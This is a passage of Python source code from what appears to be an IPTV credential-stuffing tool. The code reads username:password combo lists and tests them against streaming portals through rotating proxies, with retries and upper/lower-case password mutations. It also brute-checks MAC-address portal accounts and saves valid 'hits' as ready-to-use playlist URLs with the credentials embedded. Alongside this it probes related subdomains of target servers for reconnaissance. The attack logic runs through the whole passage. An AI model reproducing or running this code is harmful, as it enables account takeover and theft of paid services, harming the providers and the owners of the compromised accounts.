                                'stand-up', 'laugh', 'humor')):
            return "😂"
        # ── Drama ──
        if any(k in n for k in ('drama', 'romance', 'romantic', 'soap',
                                'telenovela', 'novela')):
            return "🎭"
        # ── Music / Concerts ──
        if any(k in n for k in ('music', 'mtv', 'concert', 'radio',
                                'festival', 'vevo', 'vh1', 'mtv hits',
                                'mtv live', 'kerrang')):
            return "🎵"
        # ── Sports ──
        if any(k in n for k in ('sport', 'football', 'basket', 'nba', 'nfl',
                                'ufc', 'boxing', 'soccer', 'tennis', 'golf', 'cricket', 'rugby', 'mlb', 'nhl', 'esport')):
            return "🏆"
        # ── News / Weather / Documentary ──
        if any(k in n for k in ('news', 'weather', 'documentary', 'docu',
                                'discovery', 'nat geo', 'national geographic',
                                'history', 'bbc news', 'cnn', 'sky news')):
            return "📰"
        # ── Generic Movies / VOD ──
        if any(k in n for k in ('movie', 'vod', 'film', 'cinema',
                                'box office', 'blockbuster', '4k', 'uhd',
                                'hd movies')):
            return "🍿"
        # ── Generic TV Series / Shows ──
        if any(k in n for k in ('serie', 'show', 'tv show', 'tvshow',
                                'season', 'episode', 'netflix', 'hulu',
                                'amazon prime', 'hbo', 'disney+')):
            return "🎥"
        # ── Default: TV channel ──
        return "📺"

    for cat_name in ("live", "vod", "series"):
        items = state['content'].get(cat_name, [])
        if not items:
            continue
        lines.append(
            f"═══ { _cat_icon(cat_name)} { cat_name.upper()} ({ len(items)}) ═══")
        groups = {}
        for item in items:
            flag, lbl = detect_country_flag(item)
            c = lbl if lbl else "Other"
            groups.setdefault(c, []).append(item)

        # Priority: ALL English-speaking countries first, in order
        ordered = []
        for _eng in ENGLISH_COUNTRY_PRIORITY:
            if _eng in groups:
                ordered.append((_eng, groups.pop(_eng)))
        # Then the rest by size (descending)
        for c, lst in sorted(groups.items(), key=lambda x: -len(x[1])):
            ordered.append((c, lst))

        for c, lst in ordered:
            # Flag from group label first (most reliable), then fallback
            flag = COUNTRY_LABEL_FLAGS.get(c, '')
            if not flag:
                _f1, _ = detect_country_flag(c)
                flag = _f1
            if not flag and lst:
                _f2, _ = detect_country_flag(lst[0])
                flag = _f2
            flag_str = f"{flag} " if flag else "🌐 "
            lines.append(f"  🌍 {flag_str}{c.upper()} ({len(lst)})")
            for item in lst[:50]:
                lines.append(f"    {_cat_icon(item)} {item}")
            if len(lst) > 50:
                lines.append(f"    ... +{len(lst) - 50} more")
            lines.append("")

    # ── COMPACT MODE: strip content block ──
    if STATE.get('compact_hits', False):
        try:
            del lines[_content_start:]
        except Exception:
            pass
        # Also strip content from JSON state so .json.gz stays tiny
        try:
            state['content'] = {"live": [], "vod": [], "series": []}
        except Exception:
            pass

    # ── WRITE ──
    try:
        with open(txt_path, 'w', encoding='utf-8') as f:
            f.write("\n".join(lines))
        # Gzip the TXT report if > 2 MB (saves disk, user can gunzip)
        try:
            _tsz = _C.path.getsize(txt_path)
            if _tsz > 2_000_000:
                import gzip as _gz_txt
                _gz_txt_path = txt_path + '.gz'
                with open(txt_path, 'rb') as _src:
                    with _gz_txt.open(_gz_txt_path, 'wb', compresslevel=9) as _dst:
                        _dst.write(_src.read())
                _C.remove(txt_path)
        except Exception:
            pass
    except Exception:
        pass
    # ── JSON: ALWAYS gzip (smaller, faster, transparent to code) ──
    try:
        import gzip as _gz_json
        with _gz_json.open(json_path + '.gz', 'wt', encoding='utf-8', compresslevel=9) as f:
            _json.dump(state, f, indent=2, ensure_ascii=False)
        try:
            if _C.path.exists(json_path):
                _C.remove(json_path)
        except Exception:
            pass
    except Exception:
        # Fallback: plain JSON if gzip fails (never lose a hit)
        try:
            with open(json_path, 'w', encoding='utf-8') as f:
                _json.dump(state, f, indent=2)
        except Exception:
            pass


_PORTAL_DNS_CACHE = {}
_PORTAL_DNS_LOCK = _threading.Lock()


def _get_portal_dns(portal):
    """Fast per-portal DNS info (geo cached, no TCP probes)."""
    try:
        host = (str(portal or '').split(':')[0]
                .split('/')[0]
                .replace('http://', '')
                .replace('https://', ''))
        if not host:
            return {}
        with _PORTAL_DNS_LOCK:
            if host in _PORTAL_DNS_CACHE:
                return _PORTAL_DNS_CACHE[host]
        try:
            ip = socket.gethostbyname(host)
        except Exception:
            ip = '-'
        g = {}
        if ip and ip != '-':
            try:
                g = _geo_cached(ip, timeout=3) or {}
            except Exception:
                g = {}
        result = {
            'hostname': host,
            'ip': ip,
            'country': g.get('country', '-'),
            'country_code': g.get('countryCode', ''),
            'city': g.get('city', '-'),
            'isp': g.get('isp', '-'),
        }
        with _PORTAL_DNS_LOCK:
            if len(_PORTAL_DNS_CACHE) > 500:
                try:
                    _PORTAL_DNS_CACHE.clear()
                except Exception:
                    pass
            _PORTAL_DNS_CACHE[host] = result
        return result
    except Exception:
        return {}


def _enrich_m3u_hit(job):
    portal = job['portal']
    user = job['user']
    pwd = job['pwd']
    proxy = job.get('proxy')
    exp = job.get('exp', '')
    info = job.get('info', {})
    try:
        cats = fetch_categories_and_counts(portal, user, pwd, proxy)
    except Exception:
        cats = {}
    try:
        l3_ok = verify_playlist(portal, user, pwd, proxy)
    except Exception:
        l3_ok = False


    try:
        expiry_str, expiry_ts = parse_expiry_robust(exp)
        hit_data = {
            'portal': portal, 'user': user, 'pwd': pwd,
            'expiry': expiry_str, 'exp_ts': expiry_ts,
            'm3u': f"http://{portal}/get.php?username={user}&password={pwd}&type=m3u_plus",
            'epg': f"http://{portal}/xmltv.php?username={user}&password={pwd}",
            'xtream': f"http://{portal}/player_api.php?username={user}&password={pwd}",
            'max_connections': info.get('max_connections'),
            'active_cons': info.get('active_cons'),
            'dns': _get_portal_dns(portal),
        }
        content_data = {
            'live': cats.get('live_cats', []),
            'vod': cats.get('vod_cats', []),
            'series': cats.get('series_cats', [])
        }
        if STATE.get('auto_save', True):
            txt_file = STATE.get('hit_file') or _C.path.join(
                hits_dir(), f"ALPHA_HITS_{re.sub(r'[^A-Za-z0-9_.-]', '_', portal)}.txt")
            json_file = txt_file + ".json"
            _save_nightfall_state(
                json_file,
                txt_file,
                hit_data,
                content_data,
                is_mac=False)
            
        try:
            with _DB_LOCK:
                _conn = _sqlite3.connect(_DB_PATH)
                _cur = _conn.cursor()
                _cur.execute("INSERT INTO hits (ts, mode, portal, username, password, mac, expiry, score) VALUES (?,?,?,?,?,?,?,?)",
                             (_dt.datetime.now().strftime('%Y-%m-%d %H:%M:%S'), 'M3U', portal, user, pwd, '', expiry_str, 0))
                _conn.commit()
                _conn.close()
        except Exception:
            pass
    except Exception:
        pass
    try:
        play_hit_sound()
    except Exception:
        pass


def _enrich_mac_hit(job):
    portal = job['portal']
    mac = job['mac']
    path_used = job.get('path')
    info = job.get('info', {})
    proxy = job.get('proxy')
    default_path = STATE.get('mac_path') or 'portal.php'
    m3u_link = real_host = m3u_user = m3u_pwd = None
    portal_data = {}
    try:
        _path_for_link = path_used or default_path
        _scheme_used = (
            info.get('scheme') if isinstance(
                info, dict) else None) or 'http'
        try:
            portal_data = fetch_mac_portal_data(
                portal,
                _path_for_link,
                mac,
                info.get('token'),
                proxy,
                scheme=_scheme_used)
        except Exception:
            portal_data = {}
        m3u_link, real_host, m3u_user, m3u_pwd = _mac_m3u_link(
            portal, _path_for_link, mac, info.get('token'), proxy, scheme=_scheme_used)
    except Exception:
        pass


    try:
        expiry_str, expiry_ts = parse_expiry_robust(info.get('info'))
        # Extract connections from raw MAC account_info if present
        _mac_max_c = None
        _mac_act_c = None
        try:
            _mac_info_txt = info.get('info') or ''
            if _mac_info_txt:
                _mmc = re.search(r'"max_connections"\s*:\s*"?(\d+)"?', _mac_info_txt)
                if _mmc:
                    _mac_max_c = int(_mmc.group(1))
                _mac = re.search(r'"active_cons"\s*:\s*"?(\d+)"?', _mac_info_txt)
                if _mac:
                    _mac_act_c = int(_mac.group(1))
        except Exception:
            pass
        # If M3U was extracted, fetch player_api to get real max/active
        if real_host and m3u_user and m3u_pwd and _mac_max_c is None:
            try:
                _api_url = f"http://{real_host}/player_api.php?username={m3u_user}&password={m3u_pwd}"
                _api_r = _do_get(_api_url, timeout=8, proxy=proxy)
                if _api_r is not None and _api_r.status_code == 200:
                    _api_d = _api_r.json()
                    _api_ui = _api_d.get('user_info', {}) or {}
                    try:
                        if _api_ui.get('max_connections') is not None:
                            _mac_max_c = int(str(_api_ui.get('max_connections')).strip())
                    except Exception:
                        pass
                    try:
                        if _api_ui.get('active_cons') is not None:
                            _mac_act_c = int(str(_api_ui.get('active_cons')).strip())
                    except Exception:
                        pass
            except Exception:
                pass
        hit_data = {
            'portal': portal, 'mac': mac,
            'expiry': expiry_str, 'exp_ts': expiry_ts,
            'm3u': m3u_link,
            'epg': f"http://{real_host}/xmltv.php?username={m3u_user}&password={m3u_pwd}" if real_host else None,
            'xtream': f"http://{real_host}/player_api.php?username={m3u_user}&password={m3u_pwd}" if real_host else None,
            'max_connections': _mac_max_c,
            'active_cons': _mac_act_c,
            'dns': _get_portal_dns(portal),
        }
        content_data = {
            'live': list(portal_data.get('live_cats', {}).values()),
            'vod': list(portal_data.get('vod_cats', {}).values()),
            'series': list(portal_data.get('series_cats', {}).values())
        }
        if STATE.get('auto_save', True):
            txt_file = STATE.get('mac_hit_file') or _C.path.join(
                mac_hits_dir(), f"ALPHA_MAC_HITS_{re.sub(r'[^A-Za-z0-9_.-]', '_', portal)}.txt")
            json_file = txt_file + ".json"
            _save_nightfall_state(
                json_file,
                txt_file,
                hit_data,
                content_data,
                is_mac=True)
            
        try:
            with _DB_LOCK:
                _conn = _sqlite3.connect(_DB_PATH)
                _cur = _conn.cursor()
                _cur.execute("INSERT INTO hits (ts, mode, portal, username, password, mac, expiry, score) VALUES (?,?,?,?,?,?,?,?)",
                             (_dt.datetime.now().strftime('%Y-%m-%d %H:%M:%S'), 'MAC', portal, '', '', mac, expiry_str, 0))
                _conn.commit()
                _conn.close()
        except Exception:
            pass
    except Exception:
        pass
    try:
        play_hit_sound()
    except Exception:
        pass


# ═══ RETRY QUEUE — transient failures get one more shot with a fresh proxy ═══
_RETRY_QUEUE = _queue.Queue(maxsize=2000)
_RETRY_SEEN = {}
_RETRY_LOCK = _threading.Lock()
_RETRY_STOP = _threading.Event()
_RETRY_WORKER = [None]


def _retry_enqueue(portal, combo, reason=''):
    """Queue a failed combo for a retry with a fresh proxy."""
    try:
        with _RETRY_LOCK:
            count = _RETRY_SEEN.get(combo, 0)
            if count >= 2:            # max 2 retries per combo
                return
            _RETRY_SEEN[combo] = count + 1
            if len(_RETRY_SEEN) > 50000:
                try:
                    _RETRY_SEEN.clear()
                except Exception:
                    pass
        try:
            _RETRY_QUEUE.put_nowait((portal, combo))
        except _queue.Full:
            pass
    except Exception:
        pass


def _retry_worker():
    """Consume retry queue — scan with a fresh proxy on a slow cadence."""
    while not _RETRY_STOP.is_set() and not EXIT_FLAG.is_set():
        try:
            try:
                job = _RETRY_QUEUE.get(timeout=1.0)
            except _queue.Empty:
                continue
            if job is None:
                break
            portal, combo = job
            if STOP_FLAG.is_set() or EXIT_FLAG.is_set():
                break
            if ':' not in combo:
                continue
            user, pwd = combo.split(':', 1)
            if not user or not pwd:
                continue
            # slow cadence so retries never starve the primary scan
            _time.sleep(_random.uniform(1.5, 4.0))
            if STOP_FLAG.is_set() or EXIT_FLAG.is_set():
                break
            proxy = _get_next_proxy()
            try:
                state, resp = check_combo(portal, user, pwd, proxy)
            except Exception:
                continue
            if state == 'valid' and resp is not None:
                key = f"{user}:{pwd}"
                with HIT_LOCK:
                    if key in HIT_SET:
                        continue
                    HIT_SET.add(key)
                    with STATE_LOCK:
                        STATE['hits'] += 1
                        STATE['last_hit_combo'] = key
                # Extract REAL expiry from response
                try:
                    _rd = resp.json()
                    _rui = _rd.get('user_info', {}) or {}
                    _rexp = _rui.get('exp_date', '')
                except Exception:
                    _rui = {}
                    _rexp = ''
                _rexp_disp = _ts(_rexp, "%d.%m.%Y", "UNLIMITED")
                try:
                    _hit_log_add(user, pwd, _rexp_disp, 'M3U')
                except Exception:
                    pass
                _stats_record(portal, 'hit')
                try:
                    _dedup_append(f"M3U|{portal}|{key}")
                except Exception:
                    pass
                try:
                    add_saved_server('m3u', portal, status='ONLINE')
                except Exception:
                    pass
                # Build enrichment job with REAL expiry + info
                _rjob = {
                    'kind': 'm3u', 'portal': portal,
                    'user': user, 'pwd': pwd, 'proxy': proxy,
                    'exp': _rexp,
                    'info': {
                        'max_connections': _rui.get('max_connections'),
                        'active_cons': _rui.get('active_cons'),
                        'created_at': _rui.get('created_at'),
                        'is_trial': _rui.get('is_trial'),
                        'username': _rui.get('username'),
                        'auth': _rui.get('auth')}}
                _rq_ok = False
                try:
                    _ENRICH_QUEUE.put(_rjob, timeout=3.0)
                    _rq_ok = True
                except _queue.Full:
                    _rq_ok = False
                except Exception:
                    _rq_ok = False
                if not _rq_ok:
                    # Fallback: enrich in background so we NEVER lose a hit
                    try:
                        _threading.Thread(
                            target=lambda j=_rjob: _enrich_m3u_hit(j),
                            daemon=True,
                            name="retry-enrich-fallback").start()
                    except Exception:
                        pass
                radar_add_blip(is_hit=True)
                try:
                    RADAR_BEEP.boost(2.0)
                except Exception:
                    pass
                try:
                    play_hit_sound()
                except Exception:
                    pass
        except Exception:
            _time.sleep(0.3)


def _start_retry_worker():
    if _RETRY_WORKER[0] is None or not _RETRY_WORKER[0].is_alive():
        _RETRY_WORKER[0] = _threading.Thread(
            target=_retry_worker, daemon=True, name="retry-worker")
        _RETRY_WORKER[0].start()



# ═══════════════════════════════════════════════════════════════════
#  WATERFALL MODE — Ported from WOLVES GOLDEN BULLET
#  Parallel case-mutation engine for hidden hits
# ═══════════════════════════════════════════════════════════════════
_WF_MUTATIONS = {
    'none': [],
    'upper': ['upper'],
    'lower': ['lower'],
    'both': ['upper', 'lower'],
}


def _wf_apply(s, mut):
    if mut == 'upper':
        return s.upper()
    if mut == 'lower':
        return s.lower()
    return s


def _wf_smart_order(user, pwd):
    u_upper = (user == user.upper()) and (user != user.lower())
    p_upper = (pwd == pwd.upper()) and (pwd != pwd.lower())
    if u_upper and p_upper:
        return ['lower', 'upper']
    return ['upper', 'lower']


def check_combo_with_waterfall(portal, user, pwd, proxy, mode='none'):
    muts = _WF_MUTATIONS.get(mode, [])
    if not muts:
        state, resp = check_combo(portal, user, pwd, proxy)
        return (state, resp, user, pwd)
    if _threading.active_count() > 800:
        state, resp = check_combo(portal, user, pwd, proxy)
        if state != 'invalid':
            return (state, resp, user, pwd)
        for mut in muts:
            mu, mp = _wf_apply(user, mut), _wf_apply(pwd, mut)
            if (mu, mp) == (user, pwd):
                continue
            state, resp = check_combo(portal, mu, mp, proxy)
            if state == 'valid':
                return (state, resp, mu, mp)
        return ('invalid', resp, user, pwd)
    if mode == 'both':
        muts = _wf_smart_order(user, pwd)
    requests = [(user, pwd, 'original')]
    for mut in muts:
        mu = _wf_apply(user, mut)
        mp = _wf_apply(pwd, mut)
        if (mu, mp) != (user, pwd):
            requests.append((mu, mp, mut))
    if len(requests) == 1:
        state, resp = check_combo(portal, user, pwd, proxy)
        return (state, resp, user, pwd)
    results = {}
    try:
        from concurrent.futures import ThreadPoolExecutor as _TPE, as_completed as _as_completed
        _executor = _TPE(max_workers=len(requests))
        futs = {}
        for u, p, tag in requests:
            try:
                _px = _get_next_proxy() if _PROXY_LIST else proxy
            except Exception:
                _px = proxy
            futs[_executor.submit(check_combo, portal, u, p, _px)] = (u, p, tag)
        for fut in _as_completed(futs, timeout=15):
            try:
                st, rsp = fut.result()
            except Exception:
                continue
            u, p, tag = futs[fut]
            results[tag] = (st, rsp, u, p)
        _executor.shutdown(wait=False)
    except Exception:
        state, resp = check_combo(portal, user, pwd, proxy)
        return (state, resp, user, pwd)
    if 'original' in results and results['original'][0] == 'valid':
        return results['original']
    for tag in muts:
        if tag in results and results[tag][0] == 'valid':
            return results[tag]
    if 'original' in results:
        return results['original']
    return ('error', None, user, pwd)



def _worker_run(chunk, tid):
    global HIT_LIMIT_REACHED
    portal = STATE.get('portal') or ''
    if not portal:
        return
    for combo in chunk:
        if STOP_FLAG.is_set() or EXIT_FLAG.is_set() or HIT_LIMIT_REACHED:
            break
        while PAUSE_FLAG.is_set() and not STOP_FLAG.is_set() and not EXIT_FLAG.is_set():
            _time.sleep(0.15)
        if STOP_FLAG.is_set() or EXIT_FLAG.is_set():
            break
        if ':' not in combo:
            continue
        _ban_wait(portal)  # respects per-portal backoff
        user, pwd = combo.split(':', 1)
        if not user or not pwd:
            continue
        with STATE_LOCK:
            STATE['checked'] += 1
            STATE['current_combo'] = combo
            _chk_now = STATE['checked']
            _tot_now = STATE['total']
        _stats_record(portal, 'check')
        _cpm_mark()
        if _chk_now % 500 == 0:
            try:
                _save_combo_progress(portal, _chk_now, _tot_now)
            except Exception:
                pass
        proxy = _get_next_proxy()
        eff_user, eff_pwd = user, pwd
        try:
            with STATE_LOCK:
                _wf_mode = STATE.get('waterfall_mode', 'none')
            if _wf_mode != 'none':
                state, resp, eff_user, eff_pwd = check_combo_with_waterfall(
                    portal, user, pwd, proxy, _wf_mode)
            else:
                state, resp = check_combo(portal, user, pwd, proxy)
        except Exception:
            with STATE_LOCK:
                STATE['errors'] += 1
            continue
        
        _dbg_mode = False
        try:
            with STATE_LOCK:
                _dbg_mode = STATE.get('debug_mode', False)
        except Exception:
            pass
        if _dbg_mode:
            try:
                _DEBUG_FEED.append(f"[REQ] {portal} | {eff_user}:{eff_pwd} -> {proxy}\n[RES] {state} | {str(resp)[:150]}")
            except Exception:
                pass
        if state != 'valid' or resp is None:
            continue

        try:
            _min_days = int(STATE.get('min_expiry_days', 0) or 0)
            if _min_days > 0:
                try:
                    _data_chk = resp.json()
                    _ui_chk = _data_chk.get('user_info', {}) or {}
                except Exception:
                    _ui_chk = {}
                _exp_chk = _ui_chk.get('exp_date')
                if _exp_chk:
                    _ts_chk = _parse_to_timestamp(_exp_chk)
                    if _ts_chk and _ts_chk > 0 and _ts_chk < 9999999998:
                        _days_left = int(
                            max(0, (_ts_chk - _time.time()) // 86400))
                        if _days_left < _min_days:
                            continue
        except Exception:
            pass

        key = f"{eff_user}:{eff_pwd}"
        with HIT_LOCK:
            if key in HIT_SET:
                continue
            HIT_SET.add(key)
            if len(HIT_SET) > 5_000_000:
                try:
                    HIT_SET.clear()
                except Exception:
                    pass
            with STATE_LOCK:
                STATE['hits'] += 1
                STATE['last_hit_combo'] = f"{eff_user}:{eff_pwd}"
                cur_hits = STATE['hits']
        radar_add_blip(is_hit=True)
        try:
            RADAR_BEEP.boost(3.2)
        except Exception:
            pass

        _stats_record(portal, 'hit')
        try:
            _dedup_append(f"M3U|{portal}|{eff_user}:{eff_pwd}")
        except Exception:
            pass
        try:
            add_saved_server('m3u', portal, status='ONLINE')
        except Exception:
            pass
        # ── FAST PATH: dispatch to enrichment queue, return to scanning immediately ──
        try:
            data = resp.json()
            ui = data.get('user_info', {})
            if not isinstance(ui, dict):
                ui = {}
        except Exception:
            ui = {}
        exp = ui.get('exp_date', '')
        _exp_disp = _ts(exp, "%d.%m.%Y", "UNLIMITED")
        _hit_log_add(eff_user, eff_pwd, _exp_disp, 'M3U')
        info = {'active_cons': ui.get('active_cons'),
                'max_connections': ui.get('max_connections'),
                'created_at': ui.get('created_at'),
                'is_trial': ui.get('is_trial'),
                'username': ui.get('username'), 'auth': ui.get('auth')}
        _job = {
            'kind': 'm3u', 'portal': portal, 'user': eff_user, 'pwd': eff_pwd,
            'proxy': proxy, 'exp': exp, 'info': info}
        try:
            _ENRICH_QUEUE.put(_job, timeout=3.0)
        except _queue.Full:
            # Fallback: process synchronously so we NEVER lose a hit
            try: _enrich_m3u_hit(_job)
            except Exception: pass
        _radar_beep_sequence()
        try:
            play_hit_sound()
        except Exception:
            pass
        if STATE.get('hit_limit', 0) > 0 and cur_hits >= STATE['hit_limit']:
            HIT_LIMIT_REACHED = True
            with STATE_LOCK:
                STATE['status'] = f'HIT LIMIT REACHED ({STATE["hit_limit"]})'
            STOP_FLAG.set()
            break


def load_combos_multi(paths):
    seen = set()
    combos = []
    stats = []
    for p in paths:
        try:
            with open(p, 'rb') as f:
                data = f.read()
        except Exception as e:
            stats.append((p, 0, str(e)))
            continue
        try:
            text = data.decode('utf-8', errors='ignore')
        except Exception:
            try:
                text = data.decode('latin-1', errors='ignore')
            except Exception:
                stats.append((p, 0, 'decode failed'))
                continue
        added = 0
        for line in text.splitlines():
            line = line.strip()
            if not line or line.startswith('#'):
                continue
            if ':' not in line:
                continue
            if line in seen:
                continue
            seen.add(line)
            combos.append(line)
            added += 1
        stats.append((p, added, None))
    return combos, stats

# ── Side panel hunt helpers ──


def _probe_related_host(host, target_ip, timeout=2):
    try:
        ip2 = socket.gethostbyname(host)
    except Exception:
        return (host, '', False, '-', False, {}, {})
    online = False
    port = '-'
    for pt in (443, 80):
        try:
            if _raw_tcp_probe(host, pt, timeout):
                online = True
                port = str(pt)
                break
        except Exception:
            continue
    same_ip = (ip2 == target_ip)
    gd = {}
    tls = {}
    if online:
        try:
            gd = _geo_cached(ip2, timeout=4)
        except Exception:
            gd = {}
        try:
            r = _requests.get(f"https://{host}/", timeout=3, verify=False, stream=True,
                              headers={'User-Agent': _ua(), 'Connection': 'close'})
            srv = (r.headers.get('Server', '') or '').lower()
            if 'cloudflare' in srv or 'cf-ray' in {k.lower()
                                                   for k in r.headers.keys()}:
                gd = gd or {}
                gd['_cf'] = True
                try: r.close()
                except Exception: pass
        except Exception:
            pass
    return (host, ip2, online, port, same_ip, gd, tls)
def _fallback_related_hosts(portal, ip, timeout=2, time_budget=6.0):
    results = []
    seen = set()
    t0 = _time.time()
    def _pack(host, source):
        h = (host or '').strip().lower().rstrip('.')
        if not h or h in seen:
            return
        seen.add(h)
        try:
            hp, ip2, online, port, same_ip, gd, tls = _probe_related_host(
                h, ip, timeout)
        except Exception:
            return
        if source in ('PTR', 'alias') or same_ip:
            results.append({'host': hp, 'ip': ip2 or '-', 'source': source, 'online': bool(online),
                            'port': port, 'country': (gd or {}).get('country', '-'),
                            'city': (gd or {}).get('city', '-'),
                            'timezone': (gd or {}).get('timezone', '-'),
                            'cloudflare': bool((gd or {}).get('_cf', False)), 'isp': (gd or {}).get('isp', '-')})
    try:
        rev = socket.gethostbyaddr(ip)
        if rev:
            if rev[0]:
                _pack(rev[0], 'PTR')
            for al in rev[1][:6]:
                _pack(al, 'alias')
    except Exception:
        pass
    base = ''
    parts = portal.split('.')
    if len(parts) >= 2:
        base = '.'.join(parts[-2:])
    if base and (_time.time() - t0) < time_budget:
        prefixes = ['www', 'cdn', 'api', 'panel', 'portal', 'stream', 'streaming',
                    'tv', 'live', 'iptv', 'admin', 'player', 'epg', 'm3u', 'vip',
                    'premium', 'server', 'host', 'node', 'dns', 'cdn1', 'cdn2']
        for p in prefixes:
            if (_time.time() - t0) > time_budget:
                break
            _pack(f'{p}.{base}', 'subdomain')
    results.sort(key=lambda r: (not r['online'], r['host']))
    return results


def find_related_hosts(portal, ip, timeout=2, time_budget=8.0):
    if not ip or ip == '-':
        return []
    results = []
    seen = set()
    t0 = _time.time()

    def _pack(host, source):
        h = (host or '').strip().lower().rstrip('.')
        if not h or h in seen:
            return
        seen.add(h)
        try:
            hp, ip2, online, port, same_ip, gd, tls = _probe_related_host(
                h, ip, timeout)
        except Exception:
            return
        if source in ('PTR', 'alias') or same_ip:
            results.append({'host': hp, 'ip': ip2 or '-', 'source': source, 'online': bool(online),
                            'port': port, 'country': (gd or {}).get('country', '-'),
                            'city': (gd or {}).get('city', '-'),
                            'timezone': (gd or {}).get('timezone', '-'),
                            'cloudflare': bool((gd or {}).get('_cf', False)), 'isp': (gd or {}).get('isp', '-')})
    try:
        rev = socket.gethostbyaddr(ip)
        if rev:
            if rev[0]:
                _pack(rev[0], 'PTR')
            for al in rev[1][:6]:
                _pack(al, 'alias')
    except Exception:
        pass
    base = ''
    parts = portal.split('.')
    if len(parts) >= 2:
        base = '.'.join(parts[-2:])
    if _HAS_FUTURES and _TPE is not None and base and (
            _time.time() - t0) < time_budget:
        try:
            prefixes = ['www', 'cdn', 'api', 'panel', 'portal', 'stream', 'streaming',
                        'tv', 'live', 'iptv', 'admin', 'player', 'epg', 'm3u', 'vip',
                        'premium', 'server', 'host', 'node', 'dns', 'cdn1', 'cdn2']
            with _TPE(max_workers=16) as pool:
                futs = {
                    pool.submit(
                        _probe_related_host,
                        f'{p}.{base}',
                        ip,
                        timeout): f'{p}.{base}' for p in prefixes}
                for fut in _as_completed(futs, timeout=time_budget):
                    try:
                        hp, ip2, online, port, same_ip, gd, tls = fut.result(
                            timeout=0.05)
                        if same_ip and hp not in seen:
                            seen.add(hp)
                            results.append({'host': hp, 'ip': ip2 or '-', 'source': 'subdomain',
                                            'online': bool(online), 'port': port,
                                            'country': (gd or {}).get('country', '-'),
                                            'city': (gd or {}).get('city', '-'),
                                            'timezone': (gd or {}).get('timezone', '-'),
                                            'cloudflare': bool((gd or {}).get('_cf', False)), 'isp': (gd or {}).get('isp', '-')})
                    except Exception:
                        continue
        except Exception:
            try:
                extra = _fallback_related_hosts(
                    portal, ip, timeout, time_budget)
                for e in extra:
                    if e['host'] not in seen:
                        seen.add(e['host'])
                        results.append(e)
            except Exception:
                pass
    elif base:
        try:
            extra = _fallback_related_hosts(portal, ip, timeout, time_budget)
            for e in extra:
                if e['host'] not in seen:
                    seen.add(e['host'])
                    results.append(e)
        except Exception:
            pass
    results.sort(key=lambda r: (not r['online'], r['host']))
    return results


def _save_side_panels_to_folder(portal, hosts):
    if not hosts:
        return None
    try:
        folder = side_panels_dir()
        safe_name = re.sub(r'[^A-Za-z0-9_.-]', '_', str(portal) or 'unknown')
        fpath = _C.path.join(folder, f'SIDE_PANELS_{safe_name}.txt')
        ts = _dt.datetime.now().strftime('%d.%m.%Y %H:%M:%S')
        with open(fpath, 'w', encoding='utf-8', errors='ignore') as f:
            f.write('  # ═' * 68 + '\n')
            f.write('   📡 PHANTOM RADAR  —  SIDE PANEL RECON (Bay: Entertainmet)\n')
            f.write(f'        TARGET : {portal}\n')
            f.write(f'        SCANNER: {SCANNER_USER}\n')
            f.write(f'        {AUTHOR_LINE}\n')
            f.write(f'        GENERATED: {ts}\n')
            f.write('  # ═' * 68 + '\n\n')
            online_count = sum(1 for h in hosts if h.get('online'))
            f.write(f'  TOTAL HOSTS : {len(hosts)}\n')
            f.write(f'  ONLINE      : {online_count}\n')
            f.write(f'  OFFLINE     : {len(hosts) - online_count}\n')
            f.write('\n' + '─' * 68 + '\n\n')
            for h in hosts:
                status = 'ONLINE ' if h.get('online') else 'OFFLINE'
                f.write(f'  [{status}] {h.get("host", "-")}\n')
                f.write(f'      IP        : {h.get("ip", "-")}\n')
                f.write(f'      PORT      : {h.get("port", "-")}\n')
                f.write(f'      COUNTRY   : {h.get("country", "-")}\n')
                f.write(f'      CITY      : {h.get("city", "-")}\n')
                f.write(f'      TIMEZONE  : {h.get("timezone", "-")}\n')
                f.write(f'      ISP       : {h.get("isp", "-")}\n')
                f.write(
                    f'      CLOUDFLARE: { "YES" if h.get("cloudflare") else "NO"}\n')
                f.write('  ' + '─' * 64 + '\n')
            f.write('\n' + '  # ═' * 68 + '\n')
            f.write(f'  END OF SIDE PANEL REPORT — {AUTHOR_LINE}\n')
            f.write('  # ═' * 68 + '\n')
        return fpath
    except Exception:
        return None


def _shorten(p, n=56):
    try:
        s = _C.path.relpath(p)
    except Exception:
        s = p
    if len(s) > n:
        s = '...' + s[-(n - 3):]
    return s


def _parse_selection(s, max_n):
    picks = set()
    for part in s.split(','):
        part = part.strip()
        if not part:
            continue
        if '-' in part:
            try:
                a, b = part.split('-', 1)
                a = int(a.strip())
                b = int(b.strip())
                if a > b:
                    a, b = b, a
                a = max(1, a)
                b = min(max_n, b)
                for i in range(a, b + 1):
                    picks.add(i - 1)
            except Exception:
                continue
        else:
            try:
                i = int(part)
                if 1 <= i <= max_n:
                    picks.add(i - 1)
            except Exception:
                continue
    return sorted(picks)


_SKIP_DIRS = {'__pycache__', 'node_modules', '.git', '.svn', '.hg', '.cache',
              'Android', 'obb', '.thumbnails', 'cache', 'Cache', 'temp', 'Temp',
              'proc', 'sys', 'dev', 'run', 'boot', 'lost+found',
              'Windows', 'System32', 'SysWOW64', 'Program Files', 'Program Files (x86)',
              '$Recycle.Bin', 'System Volume Information', 'AppData', 'Library',
              'site-packages', 'dist-packages', 'online_combo', 'proxy', 'hits', 'sounds'}
_COMBO_FOLDER_NAMES = {'combo', 'combos'}


# ═══ COMBO PROGRESS PERSISTENCE ═══
def _combo_progress_path(portal):
    try:
        safe = re.sub(r'[^A-Za-z0-9_.-]', '_', str(portal).split(':')[0])
        return _C.path.join(hits_dir(), f'progress_{safe}.json')
    except Exception:
        return _C.path.join(hits_dir(), 'progress_unknown.json')


def _save_combo_progress(portal, checked, total):
    try:
        p = _combo_progress_path(portal)
        tmp = p + '.tmp'
        with open(tmp, 'w', encoding='utf-8') as f:
            _json.dump({'checked': int(checked), 'total': int(total),
                        'ts': _time.time()}, f)
        try:
            _C.replace(tmp, p)
        except Exception:
            _shutil.move(tmp, p)
    except Exception:
        pass


def _load_combo_progress(portal):
    try:
        p = _combo_progress_path(portal)
        if _C.path.isfile(p):
            with open(p, 'r', encoding='utf-8') as f:
                return _json.load(f)
    except Exception:
        pass
    return None


# ═══ PER-PORTAL STATS ═══
_PORTAL_STATS = {}
_PORTAL_STATS_LOCK = _threading.Lock()


def _stats_record(portal, kind='check', hit=False):
    try:
        with _PORTAL_STATS_LOCK:
            s = _PORTAL_STATS.setdefault(portal, {
                'checked': 0, 'hits': 0, 'errors': 0, 'started': _time.time()})
            if kind == 'check':
                s['checked'] += 1
            elif kind == 'hit':
                s['hits'] += 1
            elif kind == 'error':
